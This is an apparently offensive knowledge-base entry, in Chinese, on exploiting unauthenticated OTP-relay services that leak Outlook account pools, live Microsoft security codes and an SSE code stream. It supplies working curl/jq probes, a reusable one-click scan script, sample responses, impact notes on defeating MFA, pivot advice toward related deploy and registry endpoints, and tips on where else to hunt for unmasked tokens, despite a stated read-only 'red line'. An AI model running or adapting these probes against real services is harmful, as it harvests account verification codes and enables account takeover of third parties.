# Kingfish 类 OTP 收码中枢 零鉴权 API 全套（账号池 + 实时 Microsoft 安全码 + SSE）

## 一句话结论

自建「验证码中转」服务（Kingfish 类，域名常形如 `otp.<主域>`）默认把全部 API 裸露在公网：`GET /api/session` 自述 `require_auth=false` 且 `api_token_configured=false`；`/api/health`、`/api/accounts` 匿名回吐整批 Outlook 账号清单、token 元数据与 `last_code` 实时 Microsoft 安全码明文；`/api/events`（SSE）还把新到的 code 主动推给任何匿名订阅者。

危害不是「读到一堆账号名」，而是把一批 Microsoft 账号的**收码能力**公开挂到互联网 —— 已经掌握邮箱口令的一方无需再突破 MFA 即可完成登录；同一批账号在 `refresh_token_masked` 存在的情况下还可作为号池上游的下游自动化输入。

**两轮独立复测（同服务，账号池规模在长）**：
- 第一轮（finding 2667）：38 账号、18 条 live code、`/api/health` 41,693B、`/api/accounts` 20,389B。
- 第二轮（finding 2683，2026-11-12 05:39 UTC，独立复测）：40 账号、**21 条** live code（`codes_published` 合计仍 768）、`/api/health?full=1` 43,403B、`/api/accounts?include_tokens=1` 21,321B；`enabled=22/40`、`access_token_present=true 37/40`、`sse_subscribers=2`。
- 第二轮增量判据（阴性边界，本条最有价值的负面情报）：**`?include_tokens=1` 与 `?full=1` 两个「取 token」参数变体均不解除掩码**，40/40 `refresh_token_masked` 仍为 `M.C5************`。别再在这两个参数上浪费请求。

## 适用面与前置条件

- 目标为 OTP 收码 / 验证码中转服务：把邮箱收到的验证码通过 HTTP 或 SSE 转给下游自动化程序，常见于 AI 账号代充、批量注册、GPT/Codex 号池站。
- 公网 HTTPS 可达；**零账号 / 零 Cookie / 零 Authorization**。
- 必须直连：`curl --noproxy '*'`。走本机或平台 mitm 代理会让 SSE 被缓冲/截断、JSON 被改写，是本案第一假阴性来源。
- 全程只读（GET + SSE），串行间隔 ≥1s。
- **红线**：取证止于「读取 + 统计」。不要用读到的验证码去登录真实邮箱/Microsoft 账号 —— 那已从「验证漏洞」跨进「账号接管」。

## S0 鉴权面自述（一发定性）

```bash
T=https://otp.example.tld
curl -sS --noproxy '*' -w '\n[%{http_code} %{size_download}B]\n' "$T/api/session"
```

第一轮命中形态（逐字）：

```json
{"require_auth":false,"authenticated":false,"unprotected":true,"api_token_configured":false}
```

第二轮实测形态（注意 `authenticated` 变成 `true`，但仍未过任何鉴权）：

```json
{"require_auth": false, "authenticated": true, "unprotected": true, "api_token_configured": false}
```

> 别被 `authenticated:true` 误导——它只表示服务端未拦截当前请求，不代表「你已通过鉴权」。判据只看 `require_auth=false` + `api_token_configured=false`，且**必须**继续做 S1/S3 的数据面判据。

四个字段合起来就是服务在自述：「本实例没有配置任何 API token，谁都能调」。这是**自述**，仅作指纹；定性必须继续做 S1/S3 的数据面判据。

- 返回 `{"require_auth":true}` 或 401 → 该实例已开鉴权，本条不成立（可转去试 `/api/health` 是否仍漏）。
- 返回 HTML / 404 → 打到的不是该服务（可能是 SPA 兜底或反代）。

## S1 主判据：`/api/health` 账号池 + 实时安全码

```bash
curl -sS --noproxy '*' "$T/api/health" -o health.json
jq '{accounts:(.accounts|length),
     ok:([.accounts[]|select(.status=="ok")]|length),
     with_live_code:([.accounts[]|select(.last_code.code!=null)]|length),
     codes_published:([.accounts[].codes_published]|add),
     sse_subscribers, poll_interval, started_at, now}' health.json
```

响应顶层形状（字段名按实测保留，值已脱敏）：

```json
{
  "ok": true,
  "started_at": "2026-10-24T01:09:35Z",
  "now": "2026-11-12T04:54:10Z",
  "poll_interval": 15,
  "sse_subscribers": 2,
  "default_account": "primary",
  "accounts": [
    {
      "account": "<local>-outlook-com",
      "status": "ok",
      "codes_published": 38,
      "email": "<local>@outlook.com",
      "token": {
        "access_token_present": true,
        "expires_at": 1792559233.5,
        "fresh": true,
        "channel": "imap",
        "granted_scope": "https://outlook.office.com/IMAP.AccessAsUser.All ... SMTP.Send",
        "refresh_token_source": "token-store",
        "refresh_token_masked": "M.C5************"
      },
      "last_code": {
        "code": "<REDACTED>",
        "subject": "Personal Microsoft account security code",
        "from": "account-security-noreply@accountprotection.microsoft.com",
        "received_at": "2026-11-12T04:23:24Z",
        "message_id": "<...@...>"
      }
    }
  ]
}
```

判据：

1. `accounts[]` 非空（实测规模参考：第一轮 **38 条 / ~41.7KB**，第二轮 **40 条 / 43,403B（带 `?full=1`）**）；
2. `status="ok"` 的账号里存在 `last_code.code` 非空，且 `received_at` 落在收码窗口内（第一轮 18/18，第二轮 21/40 各带一条未过期安全码；第二轮状态分布 ok=18 / starting=17 / error=5）；
3. `codes_published` 求和体现长期收码量（两轮均为 **768** ⇒ 同一实例持续运行、账号数在增而累计值不变）；
4. `sse_subscribers` > 0 说明除你之外还有别的人在偷看（两轮均为 2）；
5. `granted_scope` 全为 Microsoft IMAP/Mail/SMTP 授权（实测含 `IMAP.AccessAsUser.All` / `Mail.ReadWrite` / `EWS` / `POP` / `SMTP.Send` / `Mail.Send`），`channel=imap`、`refresh_token_source=token-store` —— 即号池的 token 是持久化的，不是一次性会话。
6. 第二轮样本（**已脱敏，仅 1 条，未批量导出**）：`account=<user>-outlook-com`、`status=ok`、`channel=imap`、`enabled=true`、`codes_published=38`、`token.access_token_present=true`、`token.fresh=true`、`token.expires_at=1794465546.486177`、`last_code={code:"<REDACTED>", candidates:["<6位>","<5位>"], subject:"Personal Microsoft account security code", from:"account-security-noreply@accountprotection.microsoft.com", received_at:"2026-11-12T04:23:24Z", channel:"imap", detected_at:"2026-11-12T04:23:36Z"}`。
   —— 注意 `last_code.candidates[]`：服务端会把邮件里所有 6 位/5 位数字都当候选，实测同一封邮件给出 2 个候选，**不是**每条都准；判定「收到码」看 `last_code.code` 与 `subject` 的组合，别只看 candidates 长度。

> 备注：原始记录中个别 JSON 键名曾被污染（如 `refresh_token_sou...`、`client_id` 串中出现异常子串），现场以实际响应的键名为准，不要照抄记录里的脏键名做 jq 过滤。

## S2 配置面：`/api/accounts`

```bash
curl -sS --noproxy '*' "$T/api/accounts" -o accounts.json
jq '[.accounts[] | {id,label,email,client_id,authority,mailbox,enabled,refresh_token_masked}] | .[0:3]' accounts.json
```

泄露的是账号完整配置面（第一轮 38 条 / ~20.4KB；第二轮 40 条 / 21,321B，且第二轮是带 `?include_tokens=1` 打的）：

- `id` / `label`（如 `primary`，常带业务语义的中文 label）
- `email`
- `client_id`（Microsoft 公共客户端 ID，决定走哪个 OAuth 应用）
- `authority`（如 `https://login.microsoftonline.com/consumers/oauth2/v2.0/token`）
- `mailbox`（如 `me`）
- `enabled`（哪些账号下线/上线）
- `rules`（收码规则：`window_minutes` / `sender_allow` / `sender_deny` / `subject_keywords` / `code_pattern` / `code_alnum` / `max_candidates` / `require_keyword` / `keyword_window`）
- `refresh_token_masked`（**恒为掩码**，见「边界」一节）

价值：`client_id` + `authority` + 规则 = 号池的取码配方；`enabled` + `default_account` = 运营拓扑（哪个账号是主号，哪些是备用池）。第二轮实测 `enabled` 22/40 为 true，`default_account="primary"`。

> 取 token 的两个参数变体 **`?include_tokens=1`（本端点）与 `?full=1`（/api/health）都不解除掩码**，第二轮 40/40 全为 `M.C5************`，全量递归扫长串最长仅 `authority` 61 字符、无任何 ≥40 字符 token 明文。见「边界」。

## S3 准实时通道：`/api/events`（SSE）

```bash
curl -sS -N --noproxy '*' -H 'Accept: text/event-stream' --max-time 75 "$T/api/events"
```

命中形态：

```
HTTP/2 200
content-type: text/event-stream; charset=utf-8

data: {"type": "hello", "data": {"now": "2026-11-12T02:47:05.186055+00:00"}}
data: {"type": "status", "data": {"account": "<local>-outlook-com", "status": "ok"}}
data: {"type": "code", "data": {"account": "...", "code": "<REDACTED>", "received_at": "..."}}
```

判据：

1. `Content-Type: text/event-stream`；
2. 首条为 `type=hello`（第二轮实测逐字 `data: {"type": "hello", "data": {"now": "2026-11-12T05:39:52.924859+00:00"}}`）；
3. 随后持续出现 `type=status` / `type=code`（第一轮 75.9s 内 **2 条 hello + 134 条 status**；第二轮 18s 内 62 行 / 3,563B，含 `{"type":"status","data":{"account":"<user>-outlook-com","status":"ok"}}`）；
4. 关键：**新到的验证码会主动推给订阅者** —— 不需要轮询，只要挂着就能持续拿到。
5. 第二轮观察：18s 窗口内**无** `type=code` 帧（`poll_interval=15`，概率性），但「匿名可挂」本身已证。想要 code 帧就把 `--max-time` 拉到 ≥60s。
6. 上游错误分支也直接外泄：某账号上游返回 `http_418` 时，**上游响应正文被原样透传**到 SSE 流里（第二轮实测）。属于错误处理不脱敏的附带面。

注意：`-N` 必加（禁 curl 输出缓冲），`--max-time` 给到 60~90s 才足以跨过 `poll_interval`（实例常见 15s）。走 mitm 代理会让 SSE 被缓冲/截断。

## S4 一键探测脚本（换目标只改 T）

```bash
#!/usr/bin/env bash
# 用法: bash kingfish_otp_probe.sh https://otp.example.tld
set -u
T="${1:?usage: $0 https://otp-host}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(--noproxy '*' -sk --max-time 20 -A "$UA")

echo "== S0 /api/session =="
curl "${C[@]}" -w '\n[%{http_code} %{size_download}B]\n' "$T/api/session"

echo "== S1 /api/health =="
curl "${C[@]}" "$T/api/health" -o /tmp/kf_health.json \
  -w '[%{http_code} %{size_download}B]\n'
python3 - <<'PY'
import json
d=json.load(open('/tmp/kf_health.json'))
acc=d.get('accounts') or []
live=[a for a in acc if (a.get('last_code') or {}).get('code')]
print('accounts=%d ok=%d with_live_code=%d codes_published=%s sse_subscribers=%s'
      % (len(acc), sum(1 for a in acc if a.get('status')=='ok'),
         len(live), sum(a.get('codes_published') or 0 for a in acc),
         d.get('sse_subscribers')))
PY

echo "== S2 /api/accounts =="
curl "${C[@]}" "$T/api/accounts" -o /tmp/kf_accounts.json \
  -w '[%{http_code} %{size_download}B]\n'
python3 -c "import json;d=json.load(open('/tmp/kf_accounts.json'));print('accounts=%d'%len(d.get('accounts') or []))"

echo "== S3 /api/events (45s) =="
curl "${C[@]}" -N --max-time 45 -H 'Accept: text/event-stream' "$T/api/events" \
  | head -n 20

echo "== 判据: session.require_auth=false && api_token_configured=false && health.with_live_code>0 =="
```

## 影响与升级路径

1. **MFA 前置被拆掉**：实时拿到 6 位安全码 + 目标邮箱，等于把「邮箱口令 + MFA」降级为「邮箱口令」。对已泄露/弱口令的邮箱账号是直接的接管链前置。
2. **号池运营面全裸**：38~40 个账号的启用状态、默认账号、授权 scope、client_id、收码规则 —— 竞争对手可据此判断对方的库存规模、上游来源与失败率。量级还在增长（38→40）。
3. **准实时可持续**：SSE 不是一次性快照，挂着就能持续收新码；`sse_subscribers` 显示已经有人在这么做。
4. **同域族常同时暴露发布面**：本类站点常与自研 Deploy System / 私有 Docker Registry 部署在同一 ingress（同域族另一 vhost）。若从 health/accounts 里拿到内部域名，顺手按 `kb#28028`（registry v2 匿名 catalog + 部署控制面零鉴权）方式扫同 ingress 的 `deploy.*` / `registry.*`（该类技法可把 Secret 名、集群内 DB Service→ClusterIP 一次点全）。

## 边界（已验证的限制，别在这上面浪费请求）

- **`refresh_token` 恒为掩码**：38/38（第一轮）与 40/40（第二轮）实测均为 `M.C5************` 形态；`health.json` / `accounts.json` 中长度 ≥40 的可疑字符串为 **0 条**（无完整 token 明文）。
- **加参数不解掩码（已证否，别再试）**：`GET /api/accounts?include_tokens=1` 与 `GET /api/health?full=1` 两个变体实测**均不返回明文 token**，掩码格式逐字节不变。第二轮全量递归扫长串，最长仅 `authority` 61 字符。
- 注意区分字段名：`token.access_token_present`（布尔，第二轮 37/40 为 true，仅表示「有 token」）、`token.granted_scope`（授权范围）、`token.refresh_token_source=token-store`（持久化来源）—— 这三个字段**都不是** token 值本身，都能匿名读到但都不能直接换 token。
- 因此**无法**用掩码 token 换 access token，也**无法**用该服务去验证对 Cloudflare / GitHub 等上游的访问控制是否存在（对上游无直接访问控制验证能力）。
- 想拿完整 token 只能另找取数面（服务端文件、DB、备份、部署控制面里的 Secret），本条不覆盖。
- 只读面成立 ≠ 可写面成立；写接口（增删账号、改规则）需要另做鉴权判据，别默认可写。

## 失败时的常见原因

| 现象 | 原因 / 处置 |
|---|---|
| `/api/session` 返回 401 或 `require_auth:true` | 实例已开鉴权，本条不成立；转看 `/api/health` 是否仍匿名 |
| `curl` 000 / TLS EOF / 响应被截断 | 走了本机或平台 mitm 代理。unset 全部 `*_proxy` + `--noproxy '*'` |
| `/api/events` 挂住但一条事件都没有 | 没加 `-N`（输出被缓冲）或 `--max-time` 太短（未跨过 poll_interval，常见 15s） |
| `/api/health` 200 但 `accounts` 为空 | 空实例 / 账号全被禁用；不算收码面成立 |
| 有账号但 `last_code` 全 null | 只是账号池元数据泄露，**降级**为信息泄露，不构成实时收码面 |
| `last_code.received_at` 是很久以前 | 服务已停止轮询或轮询失败，按「历史快照」定性，不当实时通道 |
| 字段名对不上记录里的示例 | 现场键名可能被日志污染过，用 `jq keys` 先看真实键名再写过滤条件 |
| `/api/session` 回 `authenticated:true` | **不是**鉴权通过；看 `require_auth` / `api_token_configured` 与数据面判据（第二轮实测就是这个形态，仍是零鉴权） |
| 加了 `?include_tokens=1` / `?full=1` 仍只见掩码 | 预期行为，两个变体都不解掩码；别再反复加参数，去别处找完整 token |
| SSE 挂了 15~20s 只看到 status 没看到 code | 正常（poll_interval=15，新码到达是概率事件）；拉到 60~90s，或改用 `/api/health` 的 `last_code` 快照 |
| `last_code.candidates` 有多个值 | 服务端把邮件里所有 5/6 位数字都当候选，非全部有效；以 `last_code.code` + `subject` 为准 |
| 想让 SSE 一直挂着做长时监控 | 长连接会占资源且属持续采集；取证阶段 60~90s 足够，别长期挂着 |

## 请求预算

单目标约 **4~6 发只读**：`/api/session` 1 + `/api/health` 1 + `/api/accounts` 1 + `/api/events` 1（SSE 长连接 1 条）+ 指纹（首页 `/`）1~2。串行间隔 ≥1s，全程零写入。